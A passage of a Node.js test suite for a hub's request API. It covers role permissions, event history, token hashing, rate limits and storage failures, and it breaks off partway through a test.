// Job 2c: the hub's request API — who may do what (DECISIONS 40), and how it answers. Since S1f its tokens and requests
// are in the hub's storage: every test runs on each storage kind (test/kinds.mjs).
import { test, after } from 'node:test'
import assert from 'node:assert/strict'
import { createServer } from 'node:http'
import { createHash } from 'node:crypto'
import { spawn } from 'node:child_process'
import { mkdtempSync, rmSync, writeFileSync, existsSync, readFileSync } from 'node:fs'
import { tmpdir } from 'node:os'
import { join } from 'node:path'
import { fileURLToPath } from 'node:url'
import { createRequestsApi } from '../src/api.mjs'
import { TokenBook, hubSecret, sessionToken, checkSessionToken, importTokens } from '../src/tokens.mjs'
import { RequestStore, RequestError } from '../src/store.mjs'
import { StorageError } from '../src/storage/index.mjs'
import { storageKinds } from './kinds.mjs'
import { EventLog } from '../src/events.mjs'

const DIR = mkdtempSync(join(tmpdir(), 'gw-api-'))
after(() => rmSync(DIR, { recursive: true, force: true }))
const OWNER = 'o'.repeat(20) + 'wner-token-for-tests-0123456789'
// the phone's own key (DECISIONS 80, the security review): "ship it" takes it beside the owner's token
const PHONE = { 'x-goblin-phone-key': 'gwp_' + 'ab'.repeat(32) }
const REPORT = fileURLToPath(new URL('../bin/report.mjs', import.meta.url))

for (const [kind, openKind] of storageKinds(DIR)) {
async function hub({ projects = ['demo', 'other'], storeFor = null, now, mains = {}, notice, withEvents = true, events: givenEvents = null } = {}) {
  const dir = mkdtempSync(join(DIR, 'h-'))
  const storage = await openKind()
  const state = { down: false } // the token book's storage, cut off on demand
  const book = new TokenBook({ storage: () => (state.down ? Promise.reject(new StorageError('down', 'The database cannot be reached.')) : storage) })
  const secret = hubSecret(join(dir, 'secret'))
  const stores = new Map()
  const open = storeFor ?? ((p) => {
    if (!projects.includes(p)) return null
    if (!stores.has(p)) stores.set(p, new RequestStore({ storage, project: p }))
    return stores.get(p)
  })
  // a project's main as the board reads it (readBoard's view): `mains[p]` — { readyText, questions }, changeable mid-test;
  // staleText, when set, is what a plain read (no fresh fetch asked for) still sees
  const boardFor = (p) => (mains[p] ? { read: async (o) => { if (mains[p].sawRead) mains[p].sawRead.push(o ?? null); const at = { questions: mains[p].questions ?? [], readyText: (!o?.waitFetchMs && mains[p].staleText) || (mains[p].readyText ?? null) }; const gate = mains[p].gate; if (mains[p].once) delete mains[p].gate; if (gate) await gate; if (mains[p].fails) throw new RequestError('broken', mains[p].fails); return { ref: 'refs/heads/main', commit: 'c0ffee0123456789c0ffee0123456789c0ffee01', settings: { ready: 'docs/READY.md' }, questions: at.questions, closed: [], recorded: new Set(), problems: [], readyText: at.readyText, readyProblem: mains[p].readyProblem ?? null } }, answers: null } : null)
  const events = givenEvents ?? (withEvents ? new EventLog({ storage }) : null) // DECISIONS 82: the hub's event history, on the same storage
  const handle = createRequestsApi({ book, storeFor: open, boardFor, events, listProjects: () => projects.map((name) => ({ name, dir: name === 'demo' ? '/somewhere/demo' : null })), owner: { token: OWNER, name: 'The owner' }, secret, phoneKey: (req) => req.headers['x-goblin-phone-key'] === PHONE['x-goblin-phone-key'], log: process.env.API_LOG ? console.error : () => {}, ...(now ? { now } : {}), ...(notice ? { notice } : {}) })
  const server = createServer(async (req, res) => { if (!(await handle(req, res, new URL(req.url, 'http://x')))) { res.writeHead(418); res.end() } })
  await new Promise((r) => server.listen(0, '127.0.0.1', r))
  const base = `http://127.0.0.1:${server.address().port}`
  const call = async (method, path, token, body, headers = {}) => {
    const r = await fetch(`${base}${path}`, { method, headers: { ...(token ? { authorization: `Bearer ${token}` } : {}), 'content-type': 'application/json', ...headers }, body: body === undefined ? undefined : typeof body === 'string' ? body : JSON.stringify(body) })
    return { status: r.status, body: await r.json().catch(() => null) }
  }
  return { book, storage, state, secret, base, call, dir, stores, events, close: async () => { server.close(); await storage.close({ drop: true }) } }
}

// DECISIONS 82 (2026-12-13): the reader role reads requests, the board, the ship list and events, and writes nothing
test(`${kind} (DECISIONS 82): a reader reads the requests, one request, the ship list, the projects and the events — and every write refuses it`, async (t) => {
  const h = await hub({ notice: () => {}, mains: { demo: { readyText: READY_MD(), questions: [] } } }); t.after(h.close)
  const reader = (await h.book.issue({ name: 'window', role: 'reader' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'Add a dark mode' })
  for (const path of ['/projects/demo/requests', '/projects/demo/requests/1', '/projects/demo/requests/queue', '/projects', '/events']) assert.equal((await h.call('GET', path, reader)).status, 200, path)
  assert.deepEqual((await h.call('GET', '/projects', reader)).body.you, { name: 'window', role: 'reader' })
  const before = JSON.stringify((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request)
  const eventsBefore = (await h.call('GET', '/events', OWNER)).body.events.length
  const writes = [
    ['/projects/demo/requests', { words: 'x' }], ['/projects/demo/requests', { row: 'R1' }],
    ['/projects/demo/requests/1/claim', {}], ['/projects/demo/requests/1/report', { state: 'working', words: 'x' }],
    ['/projects/demo/requests/1/ship', {}], ['/projects/demo/requests/1/withdraw', {}], ['/projects/demo/requests/1/refile', { words: 'x' }],
    ['/projects/demo/requests/1/move-on', { pull: 3, commit: 'abc1234' }], ['/projects/demo/requests/1/row-check', {}],
    ['/projects/demo/requests/1/session', { key: '0123456789abcdef', startedAt: '2026-12-13T10:00:00.000Z' }],
    ['/projects/demo/runner/tidy', {}], ['/projects/demo/runner/close-finished', { pulled: { ids: [], ns: [] } }],
    ['/projects/demo/runner/notice', { speak: 'x' }], ['/projects/demo/runner/event', { type: 'runner.up', data: {} }],
    ['/projects/demo/questions/Q1/answers', { words: 'x' }], ['/projects/demo/answers/ans_000000000000/take-back', {}],
    ['/projects/demo/nothing-here', {}], ['/events', { type: 'notice' }],
  ]
  for (const [path, body] of writes) { const r = await h.call('POST', path, reader, body); assert.ok(r.status === 403 || r.status === 405, `${path}: ${r.status}`); if (r.status === 403) assert.match(r.body.error, /reader/, path) }
  assert.equal(JSON.stringify((await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request), before) // nothing moved
  assert.equal((await h.call('GET', '/events', OWNER)).body.events.length, eventsBefore) // nothing recorded
  // the answers (the owner's and the runner's) are not a reader's
  assert.equal((await h.call('GET', '/projects/demo/answers', reader)).status, 403)
  // a reader kept to one project reads only it
  const narrow = (await h.book.issue({ name: 'narrow window', role: 'reader', projects: ['other'] })).token
  assert.equal((await h.call('GET', '/projects/demo/requests', narrow)).status, 403)
})

test(`${kind} (DECISIONS 82): the hub records what it sees — filed, claimed, sessions, ready, shipped, stopped, handed back, notices — and the runner its own up and down`, async (t) => {
  const told = []
  const h = await hub({ notice: (n) => told.push(n) }); t.after(h.close)
  const filer = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  const runner = (await h.book.issue({ name: 'bench runner', role: 'runner', machine: 'bench' })).token
  const reader = (await h.book.issue({ name: 'window', role: 'reader' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'Add a dark mode, the secret is hunter2', via: 'voice' })
  await h.call('POST', '/projects/demo/requests', filer, { words: 'Fix the login page' })
  const c = await h.call('POST', '/projects/demo/requests/1/claim', runner, {})
  assert.equal(c.status, 200)
  const session = c.body.sessionToken
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { key: '0123456789abcdef', model: 'claude-opus-5-5', kind: 'build', startedAt: '2026-12-13T10:00:00.000Z' })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', session, { state: 'ready', words: 'Done', commit: 'abc1234' })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/session', runner, { key: '0123456789abcdef', model: 'claude-opus-5-5', endedAt: '2026-12-13T10:30:00.000Z', exitCode: 0, tokens: { input: 1, output: 2, cacheRead: 3, cacheWrite: 4 }, costUsd: 1.5, turns: 9 })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', OWNER, {}, PHONE)).status, 200)
  const c2 = await h.call('POST', '/projects/demo/requests/2/claim', runner, {})
  assert.equal((await h.call('POST', '/projects/demo/requests/2/report', runner, { state: 'blocked', words: 'The session ended; tried once more', stop: { for: 'runner', why: 'ended' } })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/2/refile', runner, { words: 'again' })).status, 200)
  const c3 = await h.call('POST', '/projects/demo/requests/2/claim', runner, {})
  assert.equal((await h.call('POST', '/projects/demo/requests/2/report', c3.body.sessionToken, { state: 'blocked', words: 'Which colour?', stop: { for: 'owner', why: 'asked' } })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/runner/notice', runner, { speak: 'The disk is nearly full', text: 'about 2 GB free' })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/runner/event', runner, { type: 'runner.up', data: { commit: 'abc1234', machine: 'not-bench' } })).status, 201)
  assert.equal((await h.call('POST', '/projects/demo/runner/event', runner, { type: 'pr.merged', data: { number: 12, by: 'the merge queue' } })).status, 201)
  // what the hub records itself is never a runner's to say
  for (const type of ['request.shipped', 'request.shipping', 'session.end', 'notice', 'Bad Type', 42]) assert.equal((await h.call('POST', '/projects/demo/runner/event', runner, { type, data: {} })).status, 400, String(type))
  assert.equal((await h.call('POST', '/projects/demo/runner/event', filer, { type: 'runner.up', data: {} })).status, 403)

  const all = (await h.call('GET', '/events', reader)).body.events
  assert.deepEqual(all.map((e) => e.type), ['request.filed', 'request.filed', 'request.claimed', 'session.start', 'request.ready', 'session.end', 'request.shipping', 'request.claimed', 'request.handedBack', 'request.refiled', 'request.claimed', 'request.stopped', 'notice', 'runner.up', 'pr.merged'])
  const one = (type, i = 0) => all.filter((e) => e.type === type)[i]
  assert.deepEqual(one('request.filed').data, { n: 1, by: 'The owner', via: 'voice' })
  assert.equal(one('request.filed', 1).data.by, 'Sam')
  assert.deepEqual(one('request.claimed').data, { n: 1, machine: 'bench' })
  assert.deepEqual(one('session.start').data, { n: 1, name: '0123456789abcdef', machine: 'bench', model: 'claude-opus-5-5', kind: 'build' })
  assert.deepEqual(one('session.end').data, { n: 1, name: '0123456789abcdef', machine: 'bench', model: 'claude-opus-5-5', exitCode: 0, tokens: { input: 1, output: 2, cacheRead: 3, cacheWrite: 4 }, costUsd: 1.5, turns: 9 })
  assert.deepEqual(one('request.ready').data, { n: 1, machine: 'bench', commit: 'abc1234' })
  assert.deepEqual(one('request.shipping').data, { n: 1, by: 'The owner' })
  assert.deepEqual(one('request.handedBack').data, { n: 2, machine: 'bench', why: 'ended' })
  assert.deepEqual(one('request.stopped').data, { n: 2, machine: 'bench', for: 'owner', why: 'asked' })
  assert.deepEqual(one('notice').data, { machine: 'bench', speak: 'The disk is nearly full', text: 'about 2 GB free' })
  assert.deepEqual(one('runner.up').data, { commit: 'abc1234', machine: 'bench' }) // its machine is its token's; machine-wide
  assert.equal('project' in one('runner.up'), false)
  assert.equal(one('pr.merged').project, 'demo')
  assert.ok(all.every((e) => Number.isSafeInteger(e.id) && !Number.isNaN(Date.parse(e.at))))
  assert.ok(all.filter((e) => e.type.startsWith('request.')).every((e) => e.project === 'demo'))
  // never a token, a request's words (a session's prompt) or a transcript
  const text = JSON.stringify(all)
  for (const leak of [session, c2.body.sessionToken, runner, filer, reader, OWNER, 'hunter2', 'dark mode', 'Which colour']) assert.equal(text.includes(leak), false, leak)
  // filters, and who may read
  assert.deepEqual((await h.call('GET', '/events?type=request.claimed', OWNER)).body.events.map((e) => e.data.n), [1, 2, 2])
  assert.deepEqual((await h.call('GET', `/events?since=${all[12].id}`, OWNER)).body.events.map((e) => e.type), ['runner.up', 'pr.merged'])
  assert.equal((await h.call('GET', '/events?since=2026-12-13T00:00:00Z&limit=3', OWNER)).body.events.length, 3)
  assert.equal((await h.call('GET', '/events?project=demo', OWNER)).body.events.length, all.length - 1)
  assert.equal((await h.call('GET', '/events?since=never', OWNER)).status, 400)
  for (const who of [filer, runner, c3.body.sessionToken]) assert.equal((await h.call('GET', '/events', who)).status, 403)
  assert.equal((await h.call('GET', '/events')).status, 401)
  const narrow = (await h.book.issue({ name: 'narrow window', role: 'reader', projects: ['other'] })).token
  assert.deepEqual((await h.call('GET', '/events', narrow)).body.events, []) // only its own project's events
  assert.equal((await h.call('GET', '/events?project=demo', narrow)).status, 403)
})

// event history review 2 (2026-12-13): request.shipped means shipped — "ship it" is request.shipping, so anyone counting
// shipped requests counts each once, and never one that is only on its way
test(`${kind} (event review 2): ship it is request.shipping; request.shipped only when a request is shipped, once each`, async (t) => {
  const h = await hub({ notice: () => {} }); t.after(h.close)
  const runner = (await h.book.issue({ name: 'bench runner', role: 'runner', machine: 'bench' })).token
  const reader = (await h.book.issue({ name: 'window', role: 'reader' })).token
  for (const words of ['Add a dark mode', 'Tidy the readme']) assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words })).status, 201)
  for (const n of [1, 2]) {
    const c = await h.call('POST', `/projects/demo/requests/${n}/claim`, runner, {})
    assert.equal((await h.call('POST', `/projects/demo/requests/${n}/report`, c.body.sessionToken, { state: 'ready', words: 'Done', commit: 'abc1234' })).status, 200)
  }
  // #1: the owner says ship it; then the runner closes what finished with no pull request — #1 is shipping, #2 closes
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', OWNER, {}, PHONE)).status, 200)
  assert.deepEqual((await h.call('POST', '/projects/demo/runner/close-finished', runner, { pulled: { ids: [], ns: [] }, only: 1 })).body, { closed: [] })
  assert.deepEqual((await h.call('POST', '/projects/demo/runner/close-finished', runner, { pulled: { ids: [], ns: [] }, only: 2 })).body, { closed: [2] })
  const all = (await h.call('GET', '/events?type=request.shipping,request.shipped', reader)).body.events
  assert.deepEqual(all.filter((e) => e.type === 'request.shipping').map((e) => e.data), [{ n: 1, by: 'The owner' }])
  assert.deepEqual(all.filter((e) => e.type === 'request.shipped').map((e) => e.data.n), [2]) // exactly one, and not #1
  assert.equal(all.find((e) => e.type === 'request.shipped').data.state, 'shipped')
})

// event history review 1 (2026-12-13): recording never holds up an answer; a runner tells only its own, in their shapes
test(`${kind} (event review 1): an event storage that never answers holds up no claim, filing, report or ship`, async (t) => {
  const said = []
  const stuck = new EventLog({ storage: () => new Promise(() => {}), log: (m) => said.push(m) })
  const h = await hub({ events: stuck, notice: () => {} }); t.after(h.close)
  const runner = (await h.book.issue({ name: 'bench runner', role: 'runner', machine: 'bench' })).token
  const quick = async (p) => { const t0 = Date.now(); const r = await Promise.race([p, new Promise((_, no) => setTimeout(() => no(new Error('held up')), 2000))]); assert.ok(Date.now() - t0 < 1000); return r }
  assert.equal((await quick(h.call('POST', '/projects/demo/requests', OWNER, { words: 'Add a dark mode' }))).status, 201)
  const c = await quick(h.call('POST', '/projects/demo/requests/1/claim', runner, {}))
  assert.equal(c.status, 200)
  assert.equal((await quick(h.call('POST', '/projects/demo/requests/1/report', c.body.sessionToken, { state: 'ready', words: 'Done', commit: 'abc1234' }))).status, 200)
  assert.equal((await quick(h.call('POST', '/projects/demo/requests/1/ship', OWNER, {}, PHONE))).status, 200)
  assert.equal((await quick(h.call('POST', '/projects/demo/runner/notice', runner, { speak: 'hello' }))).status, 200)
  const e = await quick(h.call('POST', '/projects/demo/runner/event', runner, { type: 'runner.up', data: { commit: 'abc1234' } }))
  assert.equal(e.status, 202) // taken, not yet kept
})

test(`${kind} (event review 1): a runner tells only runner.*, pr.* and memory.alert, each in its shape; everything else refused`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'bench runner', role: 'runner', machine: 'bench' })).token
  const send = (type, data) => h.call('POST', '/projects/demo/runner/event', runner, { type, data })
  const good = [
    ['runner.up', { commit: 'abc1234', projects: ['demo', 'other'] }], ['runner.up', { commit: null, projects: [] }],
    ['runner.down', { commit: 'abc1234', why: 'stopped', sessionsLeft: 0 }], ['runner.updated', { commit: 'def5678', from: 'abc1234' }],
    ['runner.watchdog', { commit: 'abc1234', why: 'its loop had not come round' }], ['runner.rolledBack', { commit: 'abc1234', from: 'def5678' }],
    ['pr.opened', { number: 12 }], ['pr.held', { number: 12, by: 'the merge queue', reason: 'checks failed' }], ['pr.unheld', { number: 12 }],
    ['pr.merged', { number: 12, by: 'the merge queue' }], ['pr.closed', { number: 12, reason: 'replaced' }],
    ['memory.alert', { what: 'swap nearly full', usedMb: 7900, totalMb: 8192 }],
  ]
  for (const [type, data] of good) assert.equal((await send(type, data)).status, 201, `${type} ${JSON.stringify(data)}`)
  const bad = [
    ['request', {}], ['session', {}], ['notice', {}], ['notice.x', {}], ['request.filed', {}], ['session.end', {}], ['village.lightsOn', {}], ['runner.exploded', {}], ['pr.reopened', { number: 1 }],
    ['runner.up', { commit: 'not a sha' }], ['runner.up', { projects: ['../x'] }], ['runner.up', { prompt: 'build it' }], ['runner.down', { sessionsLeft: -1 }],
    ['runner.updated', { from: 42 }], ['runner.down', { why: { nested: true } }], ['runner.down', { why: 'x'.repeat(600) }],
    ['pr.merged', {}], ['pr.merged', { number: 0 }], ['pr.merged', { number: '12' }], ['pr.merged', { number: 12, words: 'anything at all' }], ['pr.held', { number: 12, by: ['x'] }],
    ['memory.alert', { deep: { a: 1 } }], ['memory.alert', { list: [1, 2] }], ['memory.alert', Object.fromEntries(Array.from({ length: 30 }, (_, i) => [`k${i}`, i]))],
  ]
  for (const [type, data] of bad) assert.equal((await send(type, data)).status, 400, `${type} ${JSON.stringify(data)}`)
  const proto = await h.call('POST', '/projects/demo/runner/event', runner, '{"type":"pr.merged","data":{"number":3,"__proto__":{"x":1}}}')
  assert.equal(proto.status, 400)
  assert.match(proto.body.error, /__proto__/)
  const kept = (await h.call('GET', '/events?limit=1000', OWNER)).body.events
  assert.equal(kept.length, good.length)
})

test(`${kind} (DECISIONS 82): a hub with no event history answers its routes as before, and /events says so`, async (t) => {
  const h = await hub({ withEvents: false }); t.after(h.close)
  const reader = (await h.book.issue({ name: 'window', role: 'reader' })).token
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x' })).status, 201)
  assert.equal((await h.call('GET', '/events', reader)).status, 501)
})

test(`${kind}: nobody without a token; a withdrawn or unknown token refused; a token kept to its projects`, async (t) => {
  const h = await hub(); t.after(h.close)
  assert.equal((await h.call('GET', '/projects/demo/requests')).status, 401)
  assert.equal((await h.call('GET', '/projects/demo/requests', 'gw_000000000000_' + 'a'.repeat(32))).status, 401)
  const { token } = (await h.book.issue({ name: 'night shift', role: 'filer', projects: ['demo'] }))
  assert.equal((await h.call('GET', '/projects/demo/requests', token)).status, 200)
  assert.equal((await h.call('GET', '/projects/other/requests', token)).status, 403)
  await h.book.revoke('night shift')
  assert.equal((await h.call('GET', '/projects/demo/requests', token)).status, 401)
  assert.equal((await h.call('GET', '/projects/nope/requests', OWNER)).status, 404)
  assert.equal((await h.call('GET', '/projects/Bad..Name/requests', OWNER)).status, 404)
  assert.equal((await h.call('GET', '/elsewhere', OWNER)).status, 418) // not the API's: left to the hub
  const stored = await h.storage.collection('tokens').find({})
  assert.ok(stored.every((d) => /^[0-9a-f]{64}$/.test(d.hash)) && !JSON.stringify(stored).includes(token.slice(16))) // only the hashes
})

test(`${kind}: filing: the owner as anyone he says, a filer only as itself; a runner or a session does not file`, async (t) => {
  const h = await hub(); t.after(h.close)
  const filer = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  const runner = (await h.book.issue({ name: 'bench runner', role: 'runner', machine: 'bench' })).token
  const a = await h.call('POST', '/projects/demo/requests', OWNER, { words: 'Add a dark mode', via: 'voice' })
  assert.equal(a.status, 201); assert.equal(a.body.request.byName, 'The owner'); assert.equal(a.body.request.via, 'voice')
  const b = await h.call('POST', '/projects/demo/requests', filer, { words: 'Fix the login page', byName: 'The owner' })
  assert.equal(b.status, 201); assert.equal(b.body.request.byName, 'Sam')
  assert.equal((await h.call('POST', '/projects/demo/requests', runner, { words: 'x' })).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: '  ' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, '[1]')).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, '{oops')).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'x'.repeat(70 * 1024) })).status, 413)
  const list = await h.call('GET', '/projects/demo/requests', filer)
  assert.deepEqual(list.body.requests.map((r) => r.n), [2, 1])
})

test(`${kind}: a claim: only a runner, only as its own machine; the one that lost gets 409; its session reports on its request only`, async (t) => {
  const h = await hub(); t.after(h.close)
  const one = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  const two = (await h.book.issue({ name: 'r2', role: 'runner', machine: 'laptop' })).token
  const filer = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'first' })
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'second' })
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', filer)).status, 403)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/claim', one, { machine: 'laptop' })).status, 403)
  const [x, y] = await Promise.all([h.call('POST', '/projects/demo/requests/1/claim', one), h.call('POST', '/projects/demo/requests/1/claim', two)])
  assert.deepEqual([x.status, y.status].sort(), [200, 409])
  const won = x.status === 200 ? x : y
  assert.match(won.body.request.updates.at(-1).words, /runner on (bench|laptop)/)
  const st = won.body.sessionToken
  assert.deepEqual({ ...checkSessionToken(h.secret, st), by: undefined }, { project: 'demo', id: won.body.request.id, k: 1, by: undefined })
  const second = (await h.call('GET', '/projects/demo/requests/2', OWNER)).body.request
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'working', words: 'tests first' })).status, 200)
  assert.equal((await h.call('POST', `/projects/demo/requests/${second.id}/report`, st, { state: 'working', words: 'not mine' })).status, 403)
  assert.equal((await h.call('GET', `/projects/demo/requests/${second.id}`, st)).status, 403)
  assert.equal((await h.call('GET', '/projects/demo/requests', st)).status, 403)
  assert.equal((await h.call('POST', '/projects/other/requests/1/report', st, { state: 'working', words: 'x' })).status, 403) // another project's
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'shipped', words: 'x', commit: 'abc1234' })).status, 400)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', sessionToken('f'.repeat(64), { project: 'demo', id: won.body.request.id, k: 1, by: '0'.repeat(12) }), { state: 'working', words: 'x' })).status, 401) // another hub's
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', st)).status, 403)
})

test(`${kind}: ship it is the owner's alone; a filer withdraws only its own`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  const sam = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  const kim = (await h.book.issue({ name: 'Kim', role: 'filer' })).token
  await h.call('POST', '/projects/demo/requests', sam, { words: 'one' })
  await h.call('POST', '/projects/demo/requests', sam, { words: 'two' })
  const { sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', st, { state: 'ready', words: 'done', commit: 'abc1234' })).status, 200)
  for (const tok of [sam, runner, st]) assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', tok)).status, 403)
  const shipped = await h.call('POST', '/projects/demo/requests/1/ship', OWNER, undefined, PHONE)
  assert.equal(shipped.status, 200); assert.equal(shipped.body.request.state, 'shipping'); assert.equal(shipped.body.request.shipBy, 'The owner')
  assert.equal((await h.call('POST', '/projects/demo/requests/1/ship', OWNER, undefined, PHONE)).status, 409)
  assert.equal((await h.call('POST', '/projects/demo/requests/2/withdraw', kim)).status, 403)
  const w = await h.call('POST', '/projects/demo/requests/2/withdraw', sam, { words: 'not needed' })
  assert.equal(w.status, 200); assert.equal(w.body.request.withdrawnBy, 'Sam')
  assert.equal((await h.call('POST', '/projects/demo/requests/99/withdraw', OWNER)).status, 404)
  assert.equal((await h.call('POST', '/projects/demo/requests/abc/withdraw', OWNER)).status, 400)
})

test(`${kind}: a report sent again with the same x-report-id is saved once; a new id is a new report`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const { sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  const send = (id) => h.call('POST', '/projects/demo/requests/1/report', st, { state: 'working', words: 'halfway' }, { 'x-report-id': id })
  const a = await send('aaaaaaaaaaaaaaaa'), b = await send('aaaaaaaaaaaaaaaa'), c = await send('bbbbbbbbbbbbbbbb')
  assert.deepEqual([a.status, b.status, c.status], [200, 200, 200])
  assert.equal(b.body.request.id, a.body.request.id)
  const r = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(r.updates.filter((u) => u.words === 'halfway').length, 2)
})

test(`${kind}: the runner's moves are the runner's; a store that cannot serve answers 503`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  const sam = (await h.book.issue({ name: 'Sam', role: 'filer' })).token
  assert.equal((await h.call('POST', '/projects/demo/runner/tidy', sam, {})).status, 403)
  assert.deepEqual((await h.call('POST', '/projects/demo/runner/tidy', runner, {})).body, { done: [] })
  assert.equal((await h.call('POST', '/projects/demo/runner/close-finished', runner, {})).status, 400)
  assert.deepEqual((await h.call('POST', '/projects/demo/runner/close-finished', runner, { pulled: { ids: [], ns: [] } })).body, { closed: [] })
  assert.equal((await h.call('GET', '/projects/demo/requests/queue', sam)).status, 403)
  assert.equal((await h.call('GET', '/projects/demo/requests/queue', runner)).status, 200)
  const locked = await hub({ storeFor: () => { throw new RequestError('locked', 'Another process has it open.') } }); t.after(locked.close)
  assert.equal((await locked.call('GET', '/projects/demo/requests', OWNER)).status, 503)
  h.state.down = true // a token book that cannot be reached: nothing accepted, said plainly
  const r = await h.call('GET', '/projects/demo/requests', runner)
  assert.equal(r.status, 503); assert.match(r.body.error, /storage cannot serve/)
  assert.equal((await h.call('GET', '/projects/demo/requests', OWNER)).status, 200) // the owner still gets in
})

test(`${kind}: a filer files thirty an hour; then it waits`, async (t) => {
  let clock = 1_000_000
  const h = await hub({ now: () => clock }); t.after(h.close)
  const bot = (await h.book.issue({ name: 'bot', role: 'filer' })).token
  for (let i = 0; i < 30; i++) assert.equal((await h.call('POST', '/projects/demo/requests', bot, { words: `job ${i}` })).status, 201)
  assert.equal((await h.call('POST', '/projects/demo/requests', bot, { words: 'one more' })).status, 429)
  assert.equal((await h.call('POST', '/projects/demo/requests', OWNER, { words: 'the owner is not held' })).status, 201)
  clock += 3_600_001
  assert.equal((await h.call('POST', '/projects/demo/requests', bot, { words: 'an hour on' })).status, 201)
})

test(`${kind}: the report command, end to end, with the token the claim gave`, async (t) => {
  const h = await hub(); t.after(h.close)
  const runner = (await h.book.issue({ name: 'r1', role: 'runner', machine: 'bench' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const { request, sessionToken: st } = (await h.call('POST', '/projects/demo/requests/1/claim', runner)).body
  const env = { ...process.env, GOBLIN_HUB_URL: `${h.base}/projects/demo`, GOBLIN_HUB_TOKEN: st, GOBLIN_REQUEST_ID: request.id }
  const code = await new Promise((r) => spawn(process.execPath, [REPORT, request.id, 'ready', 'Done; pull request #4', 'abc1234'], { env, stdio: 'ignore' }).on('close', r))
  assert.equal(code, 0)
  const after = (await h.call('GET', '/projects/demo/requests/1', OWNER)).body.request
  assert.equal(after.state, 'ready'); assert.equal(after.commit, 'abc1234')
})

test(`${kind}: tokens: issued once, kept as hashes, names unique among the live ones`, async (t) => {
  const storage = await openKind(); t.after(() => storage.close({ drop: true }))
  const book = new TokenBook({ storage })
  const { token, entry } = await book.issue({ name: 'Sam', role: 'filer' })
  assert.match(token, /^gw_[0-9a-f]{12}_[\w-]{32}$/); assert.equal(entry.hash, undefined)
  assert.equal((await new TokenBook({ storage }).check(token)).name, 'Sam') // another book (another hub) sees it
  await assert.rejects(book.issue({ name: 'sam', role: 'filer' }), /already/)
  await assert.rejects(book.issue({ name: 'r', role: 'runner' }), /machine/)
  await assert.rejects(book.issue({ name: 'f', role: 'filer', machine: 'x' }), /Only a runner/)
  await assert.rejects(book.issue({ name: 'x', role: 'owner' }), /role/)
  await assert.rejects(book.issue({ name: '../x', role: 'filer' }), /name/)
  await book.revoke('Sam')
  assert.equal(await book.check(token), null)
  await assert.rejects(book.revoke('Sam'), /No live token/)
  assert.equal((await book.issue({ name: 'Sam', role: 'filer' })).entry.name, 'Sam') // a new one, after the old was withdrawn
  assert.deepEqual((await book.list()).map((x) => [x.name, !!x.revokedAt, x.hash]), [['Sam', true, undefined], ['Sam', false, undefined]])
  const dir = mkdtempSync(join(DIR, 'b-'))
  assert.equal(hubSecret(join(dir, 's')), hubSecret(join(dir, 's')))
})

test(`${kind}: review 1: a session token lasts as long as its claim and its runner; a runner keeps to its own machine's claims`, async (t) => {
  const h = await hub(); t.after(h.close)
  const a = (await h.book.issue({ name: 'ra', role: 'runner', machine: 'bench' })).token
  const b = (await h.book.issue({ name: 'rb', role: 'runner', machine: 'laptop' })).token
  await h.call('POST', '/projects/demo/requests', OWNER, { words: 'one' })
  const first = (await h.call('POST', '/projects/demo/requests/1/claim', a)).body.sessionToken
  // another machine's runner leaves it alone
  for (const [path, body] of [['report', { state: 'blocked', words: 'x' }], ['refile', { words: 'x' }], ['move-on', { pull: 3, commit: 'abc1234' }]])
    assert.equal((await h.call('POST', `/projects/demo/requests/1/${path}`, b, body)).status, 403, path)
  // handed back and claimed again: the first session's token is over
  assert.equal((await h.call('POST', '/projects/demo/requests/1/report', a, { state: 'blocked', words: 'stuck', stop: { for: 'runner', why: 'ended' } })).status, 200)
  assert.equal((await h.call('POST', '/projects/demo/requests/1/refile', a, { words: 'again' })).status, 200)
